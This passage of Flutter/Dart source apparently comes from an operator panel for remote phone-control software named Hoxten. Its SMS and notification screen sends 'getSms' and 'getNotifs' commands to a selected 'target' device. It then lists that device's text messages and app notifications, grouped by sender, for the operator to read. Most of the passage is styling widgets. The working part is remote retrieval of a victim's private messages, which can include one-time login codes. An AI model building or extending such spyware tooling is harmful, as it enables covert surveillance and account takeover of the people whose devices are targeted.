          Positioned(bottom: 100, left: -30, child: Container(width: 260, height: 260, decoration: BoxDecoration(shape: BoxShape.circle, gradient: RadialGradient(colors: [HoxtenThemeColors.blue.withOpacity(0.05), Colors.transparent])))),
          Positioned.fill(
            child: DecoratedBox(
              decoration: BoxDecoration(
                gradient: RadialGradient(center: const Alignment(0, 0.35), radius: 1.05, colors: [Colors.transparent, HoxtenThemeColors.b0.withOpacity(0.3)]),
              ),
            ),
          ),
        ],
      ),
    );
  }
}

class _ControlPatternPainter extends CustomPainter {
  const _ControlPatternPainter();

  @override
  void paint(Canvas canvas, Size size) {
    const step = 28.0;
    final grid = Paint()..strokeWidth = 0.5..color = HoxtenThemeColors.blue.withOpacity(0.04);
    for (var x = 0.0; x <= size.width; x += step) canvas.drawLine(Offset(x, 0), Offset(x, size.height), grid);
    for (var y = 0.0; y <= size.height; y += step) canvas.drawLine(Offset(0, y), Offset(size.width, y), grid);

    final fade = Paint()
      ..shader = LinearGradient(
        begin: Alignment.topCenter,
        end: Alignment.bottomCenter,
        colors: [HoxtenThemeColors.b0.withOpacity(0.4), Colors.transparent, HoxtenThemeColors.b0.withOpacity(0.55)],
        stops: const [0, 0.5, 1],
      ).createShader(Rect.fromLTWH(0, 0, size.width, size.height));
    canvas.drawRect(Rect.fromLTWH(0, 0, size.width, size.height), fade);
  }

  @override
  bool shouldRepaint(covariant CustomPainter oldDelegate) => false;
}

class _ControlNoDeviceState extends StatelessWidget {
  const _ControlNoDeviceState({this.onPickDevice});
  final VoidCallback? onPickDevice;

  @override
  Widget build(BuildContext context) {
    return Container(
      width: double.infinity,
      constraints: const BoxConstraints(maxWidth: 320),
      padding: const EdgeInsets.symmetric(vertical: 36, horizontal: 24),
      decoration: BoxDecoration(
        borderRadius: BorderRadius.circular(HoxtenThemeColors.radius),
        gradient: const LinearGradient(begin: Alignment.topLeft, end: Alignment.bottomRight, colors: [Color(0xCC0D1E38), Color(0xE6081428)]),
        border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.18)),
      ),
      child: Column(
        mainAxisSize: MainAxisSize.min,
        children: [
          Container(
            width: 60, height: 60,
            decoration: BoxDecoration(borderRadius: BorderRadius.circular(16), color: const Color(0xFF0D1E38).withOpacity(0.85), border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.18))),
            alignment: Alignment.center,
            child: const Icon(Icons.smartphone_outlined, size: 28, color: HoxtenThemeColors.textDim),
          ),
          const SizedBox(height: 14),
          Text('No Device Selected', textAlign: TextAlign.center, style: HoxtenThemeTypography.title(color: HoxtenThemeColors.t1).copyWith(letterSpacing: 1)),
          const SizedBox(height: 14),
          Text('Pilih device di tab Devices', textAlign: TextAlign.center, style: HoxtenThemeTypography.tag(fontSize: 8, color: HoxtenThemeColors.t2).copyWith(letterSpacing: 2)),
          if (onPickDevice != null) ...[
            const SizedBox(height: 20),
            TextButton.icon(
              onPressed: onPickDevice,
              style: TextButton.styleFrom(foregroundColor: HoxtenThemeColors.blue2, padding: const EdgeInsets.symmetric(horizontal: 14, vertical: 8), minimumSize: Size.zero, tapTargetSize: MaterialTapTargetSize.shrinkWrap),
              icon: Icon(Icons.arrow_forward_rounded, size: 14, color: HoxtenThemeColors.blue2.withOpacity(0.85)),
              label: Text('KE DEVICES', style: HoxtenThemeTypography.button().copyWith(fontSize: 10, letterSpacing: 1.6, color: HoxtenThemeColors.blue2)),
            ),
          ],
        ],
      ),
    );
  }
}

class ControlTile extends StatelessWidget {
  const ControlTile({
    super.key,
    required this.title,
    required this.subtitle,
    required this.icon,
    this.color = HoxtenThemeColors.cyan,
    this.onTap,
    this.trailing,
    this.bottom,
  });

  final String title;
  final String subtitle;
  final IconData icon;
  final Color color;
  final VoidCallback? onTap;
  final Widget? trailing;
  final Widget? bottom;

  @override
  Widget build(BuildContext context) {
    return Material(
      color: HoxtenThemeColors.b2,
      borderRadius: BorderRadius.circular(16),
      child: InkWell(
        borderRadius: BorderRadius.circular(16),
        splashColor: HoxtenThemeColors.cyan.withOpacity(0.1),
        highlightColor: HoxtenThemeColors.blue.withOpacity(0.08),
        onTap: onTap,
        child: Ink(
          decoration: BoxDecoration(
            borderRadius: BorderRadius.circular(16),
            border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.16)),
            gradient: LinearGradient(begin: Alignment.topLeft, end: Alignment.bottomRight, colors: [HoxtenThemeColors.b3.withOpacity(0.35), HoxtenThemeColors.b2]),
          ),
          child: Padding(
            padding: const EdgeInsets.all(16),
            child: Column(
              crossAxisAlignment: CrossAxisAlignment.start,
              mainAxisSize: MainAxisSize.min,
              children: [
                Row(
                  children: [
                    Container(
                      width: 42, height: 42,
                      decoration: BoxDecoration(borderRadius: BorderRadius.circular(12), color: color.withOpacity(0.12), border: Border.all(color: color.withOpacity(0.28))),
                      child: Icon(icon, size: 22, color: color),
                    ),
                    if (trailing != null) ...[const Spacer(), trailing!],
                  ],
                ),
                const SizedBox(height: 14),
                Text(title, style: HoxtenThemeTypography.style(fontSize: 13, fontWeight: FontWeight.w600, color: HoxtenThemeColors.t0)),
                const SizedBox(height: 4),
                Text(subtitle, style: HoxtenThemeTypography.bodySmall()),
                if (bottom != null) ...[const SizedBox(height: 8), bottom!],
              ],
            ),
          ),
        ),
      ),
    );
  }
}

class HoxtenSwitch extends StatelessWidget {
  const HoxtenSwitch({super.key, required this.value, required this.onChanged, this.activeColor = HoxtenThemeColors.cyan});
  final bool value;
  final ValueChanged<bool> onChanged;
  final Color activeColor;

  @override
  Widget build(BuildContext context) {
    return Transform.scale(
      scale: 0.88,
      child: Switch.adaptive(
        value: value,
        activeTrackColor: activeColor.withOpacity(0.45),
        activeThumbColor: activeColor,
        inactiveThumbColor: HoxtenThemeColors.t2,
        inactiveTrackColor: HoxtenThemeColors.b0.withOpacity(0.8),
        onChanged: onChanged,
      ),
    );
  }
}

// ═════════════════════════════════════════════════════════════════════════
// SMS & NOTIFICATION SCREEN
// ═════════════════════════════════════════════════════════════════════════

class HoxtenSmsScreen extends StatefulWidget {
  const HoxtenSmsScreen({super.key});
  @override State<HoxtenSmsScreen> createState() => _HoxtenSmsScreenState();
}

class _HoxtenSmsScreenState extends State<HoxtenSmsScreen> with SingleTickerProviderStateMixin {
  final _cmd = HoxtenCommandService();
  late final TabController _tabs;
  String? _selectedKey;

  @override
  void initState() {
    super.initState();
    _tabs = TabController(length: 2, vsync: this);
    WidgetsBinding.instance.addPostFrameCallback((_) { _loadSms(); _loadNotifs(); });
  }

  @override
  void dispose() { _tabs.dispose(); super.dispose(); }

  Future<void> _send(String command) async {
    final socket = context.read<HoxtenSocketService>();
    final token = socket.commandToken;
    final id = socket.selectedDeviceId;
    if (id == null || token == null) return;
    await _cmd.send(token: token, deviceId: id, command: command, value: '');
  }
  Future<void> _loadSms() => _send('getSms');
  Future<void> _loadNotifs() => _send('getNotifs');

  @override
  Widget build(BuildContext context) {
    final socket = context.watch<HoxtenSocketService>();
    final id = socket.selectedDeviceId;

    if (id == null) {
      return ColoredBox(
        color: HoxtenThemeColors.b0,
        child: Center(
          child: Column(
            mainAxisSize: MainAxisSize.min,
            children: [
              Icon(Icons.chat_bubble_outline_rounded, size: 40, color: HoxtenThemeColors.t2.withOpacity(0.5)),
              const SizedBox(height: 12),
              Text('Pilih device dulu', style: HoxtenThemeTypography.title()),
              const SizedBox(height: 4),
              Text('Buka tab Devices untuk memilih target', style: HoxtenThemeTypography.bodySmall()),
            ],
          ),
        ),
      );
    }

    final smsGrouped = DevicePayload.groupConversations(socket.smsByDevice[id] ?? []);
    final notifGrouped = DevicePayload.groupConversations(socket.notifsByDevice[id] ?? []);

    return ColoredBox(
      color: HoxtenThemeColors.b0,
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.stretch,
        children: [
          const HoxtenSectionLabel('Pesan & Notifikasi'),
          Padding(
            padding: const EdgeInsets.fromLTRB(16, 0, 16, 8),
            child: Container(
              height: 40,
              decoration: BoxDecoration(
                borderRadius: BorderRadius.circular(12),
                color: HoxtenThemeColors.b2,
                border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.14)),
              ),
              child: TabBar(
                controller: _tabs,
                onTap: (_) => setState(() => _selectedKey = null),
                indicatorSize: TabBarIndicatorSize.tab,
                dividerColor: Colors.transparent,
                indicator: BoxDecoration(
                  borderRadius: BorderRadius.circular(10),
                  gradient: LinearGradient(colors: [HoxtenThemeColors.blue.withOpacity(0.22), HoxtenThemeColors.cyan.withOpacity(0.1)]),
                  border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.28)),
                ),
                labelColor: HoxtenThemeColors.blue2,
                unselectedLabelColor: HoxtenThemeColors.t2,
                labelStyle: HoxtenThemeTypography.style(fontSize: 11, fontWeight: FontWeight.w700, letterSpacing: 1.2),
                unselectedLabelStyle: HoxtenThemeTypography.style(fontSize: 11, fontWeight: FontWeight.w500, letterSpacing: 0.8),
                tabs: const [Tab(text: 'SMS'), Tab(text: 'NOTIFIKASI')],
              ),
            ),
          ),
          Expanded(
            child: TabBarView(
              controller: _tabs,
              children: [
                _ConversationPane(emptyLabel: 'Belum ada pesan SMS', grouped: smsGrouped, selectedKey: _selectedKey, onSelect: (k) => setState(() => _selectedKey = k), onBack: () => setState(() => _selectedKey = null), onRefresh: _loadSms),
                _ConversationPane(emptyLabel: 'Belum ada notifikasi', grouped: notifGrouped, selectedKey: _selectedKey, onSelect: (k) => setState(() => _selectedKey = k), onBack: () => setState(() => _selectedKey = null), onRefresh: _loadNotifs),
              ],
            ),
          ),
        ],
      ),
    );
  }
}

class _ConversationPane extends StatelessWidget {
  const _ConversationPane({required this.emptyLabel, required this.grouped, required this.selectedKey, required this.onSelect, required this.onBack, required this.onRefresh});
  final String emptyLabel;
  final Map<String, List<Map<String, dynamic>>> grouped;
  final String? selectedKey;
  final ValueChanged<String> onSelect;
  final VoidCallback onBack;
  final VoidCallback onRefresh;

  @override
  Widget build(BuildContext context) {
    if (selectedKey != null && grouped.containsKey(selectedKey)) {
      return _MessageDetail(title: selectedKey!, messages: grouped[selectedKey]!, onBack: onBack);
    }
    return _AppList(emptyLabel: emptyLabel, grouped: grouped, onSelect: onSelect, onRefresh: onRefresh);
  }
}

class _AppList extends StatelessWidget {
  const _AppList({required this.emptyLabel, required this.grouped, required this.onSelect, required this.onRefresh});
  final String emptyLabel;
  final Map<String, List<Map<String, dynamic>>> grouped;
  final ValueChanged<String> onSelect;
  final VoidCallback onRefresh;

  @override
  Widget build(BuildContext context) {
    if (grouped.isEmpty) {
      return ListView(
        padding: const EdgeInsets.fromLTRB(16, 8, 16, 100),
        children: [
          const SizedBox(height: 40),
          Center(child: Text(emptyLabel, style: HoxtenThemeTypography.body())),
          const SizedBox(height: 16),
          Center(child: _RefreshButton(onPressed: onRefresh)),
        ],
      );
    }

    return ListView(
      padding: const EdgeInsets.fromLTRB(16, 4, 16, 100),
      children: [
        Padding(
          padding: const EdgeInsets.only(bottom: 12),
          child: Row(
            children: [
              Text('${grouped.length} percakapan', style: HoxtenThemeTypography.bodySmall()),
              const Spacer(),
              _RefreshButton(onPressed: onRefresh, compact: true),
            ],
          ),
        ),
        ...grouped.entries.map((e) {
          final preview = e.value.isNotEmpty ? e.value.first['body']?.toString() ?? '' : '';
          final initial = e.key.isNotEmpty ? e.key.substring(0, 1).toUpperCase() : '?';

          return Padding(
            padding: const EdgeInsets.only(bottom: 9),
            child: _SmsAppItem(initial: initial, name: e.key, count: e.value.length, preview: preview, onTap: () => onSelect(e.key)),
          );
        }),
      ],
    );
  }
}

class _SmsAppItem extends StatelessWidget {
  const _SmsAppItem({required this.initial, required this.name, required this.count, required this.preview, required this.onTap});
  final String initial;
  final String name;
  final int count;
  final String preview;
  final VoidCallback onTap;

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onTap,
        borderRadius: BorderRadius.circular(14),
        child: Ink(
          decoration: BoxDecoration(
            borderRadius: BorderRadius.circular(14),
            gradient: LinearGradient(begin: Alignment.topLeft, end: Alignment.bottomRight, colors: [const Color(0xFF0D1E38).withOpacity(0.7), const Color(0xFF081428).withOpacity(0.85)]),
            border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.12)),
          ),
          child: Padding(
            padding: const EdgeInsets.all(14),
            child: Row(
              children: [
                Container(
                  width: 42, height: 42,
                  decoration: BoxDecoration(borderRadius: BorderRadius.circular(12), color: HoxtenThemeColors.blue.withOpacity(0.1), border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.22))),
                  child: Center(child: Text(initial, style: HoxtenThemeTypography.style(fontSize: 16, fontWeight: FontWeight.w700, color: HoxtenThemeColors.blue2))),
                ),
                const SizedBox(width: 14),
                Expanded(
                  child: Column(
                    crossAxisAlignment: CrossAxisAlignment.start,
                    children: [
                      Row(
                        children: [
                          Expanded(child: Text(name, maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.style(fontSize: 14, fontWeight: FontWeight.w600, color: HoxtenThemeColors.t0))),
                          const SizedBox(width: 8),
                          Container(
                            padding: const EdgeInsets.symmetric(horizontal: 8, vertical: 2),
                            decoration: BoxDecoration(color: HoxtenThemeColors.blue.withOpacity(0.15), borderRadius: BorderRadius.circular(20)),
                            child: Text('$count', style: HoxtenThemeTypography.style(fontSize: 9, fontWeight: FontWeight.w700, color: HoxtenThemeColors.blue2)),
                          ),
                        ],
                      ),
                      if (preview.isNotEmpty) ...[
                        const SizedBox(height: 4),
                        Text(preview, maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.bodySmall()),
                      ],
                    ],
                  ),
                ),
                const SizedBox(width: 8),
                Icon(Icons.chevron_right_rounded, size: 18, color: HoxtenThemeColors.t2),
              ],
            ),
          ),
        ),
      ),
    );
  }
}

class _MessageDetail extends StatelessWidget {
  const _MessageDetail({required this.title, required this.messages, required this.onBack});
  final String title;
  final List<Map<String, dynamic>> messages;
  final VoidCallback onBack;

  @override
  Widget build(BuildContext context) {
    return Column(
      crossAxisAlignment: CrossAxisAlignment.stretch,
      children: [
        Padding(
          padding: const EdgeInsets.fromLTRB(8, 4, 16, 8),
          child: Row(
            children: [
              IconButton(onPressed: onBack, icon: const Icon(Icons.arrow_back_ios_new_rounded, size: 16, color: HoxtenThemeColors.blue2)),
              Expanded(child: Text(title, maxLines: 1, overflow: TextOverflow.ellipsis, style: HoxtenThemeTypography.title().copyWith(fontSize: 15))),
            ],
          ),
        ),
        Expanded(
          child: messages.isEmpty
              ? Center(child: Text('Tidak ada pesan', style: HoxtenThemeTypography.bodySmall()))
              : ListView.separated(
                  padding: const EdgeInsets.fromLTRB(16, 0, 16, 100),
                  itemCount: messages.length,
                  separatorBuilder: (context, index) => const SizedBox(height: 9),
                  itemBuilder: (_, i) {
                    final msg = messages[i];
                    return _SmsMsgCard(sender: msg['title']?.toString() ?? '—', body: msg['body']?.toString() ?? '-', time: msg['date']?.toString() ?? '');
                  },
                ),
        ),
      ],
    );
  }
}

class _SmsMsgCard extends StatelessWidget {
  const _SmsMsgCard({required this.sender, required this.body, required this.time});
  final String sender;
  final String body;
  final String time;

  @override
  Widget build(BuildContext context) {
    return Container(
      padding: const EdgeInsets.fromLTRB(14, 12, 14, 12),
      decoration: BoxDecoration(
        color: HoxtenThemeColors.b3.withOpacity(0.6),
        borderRadius: BorderRadius.circular(12),
        border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.12)),
      ),
      child: Column(
        crossAxisAlignment: CrossAxisAlignment.start,
        children: [
          Row(
            children: [
              Expanded(child: Text(sender, style: HoxtenThemeTypography.style(fontSize: 13, fontWeight: FontWeight.w600, color: HoxtenThemeColors.blue2))),
              if (time.isNotEmpty) Text(time, style: HoxtenThemeTypography.style(fontSize: 10, fontWeight: FontWeight.w500, color: HoxtenThemeColors.t2, letterSpacing: 0.2)),
            ],
          ),
          const SizedBox(height: 6),
          Text(body, style: HoxtenThemeTypography.body().copyWith(fontSize: 13, height: 1.5)),
        ],
      ),
    );
  }
}

class _RefreshButton extends StatelessWidget {
  const _RefreshButton({required this.onPressed, this.compact = false});
  final VoidCallback onPressed;
  final bool compact;

  @override
  Widget build(BuildContext context) {
    return Material(
      color: Colors.transparent,
      child: InkWell(
        onTap: onPressed,
        borderRadius: BorderRadius.circular(compact ? 8 : 10),
        child: Ink(
          padding: EdgeInsets.symmetric(horizontal: compact ? 12 : 20, vertical: compact ? 5 : 10),
          decoration: BoxDecoration(
            color: HoxtenThemeColors.blue.withOpacity(0.1),
            borderRadius: BorderRadius.circular(compact ? 8 : 10),
            border: Border.all(color: HoxtenThemeColors.blue.withOpacity(0.3)),
          ),
          child: Row(
            mainAxisSize: MainAxisSize.min,
            children: [
              Icon(Icons.refresh_rounded, size: compact ? 14 : 16, color: HoxtenThemeColors.blue2),
              if (!compact) ...[
                const SizedBox(width: 8),
                Text('Refresh', style: HoxtenThemeTypography.button().copyWith(fontSize: 13, color: HoxtenThemeColors.blue2)),
              ],
            ],
          ),
        ),
      ),
    );
  }
}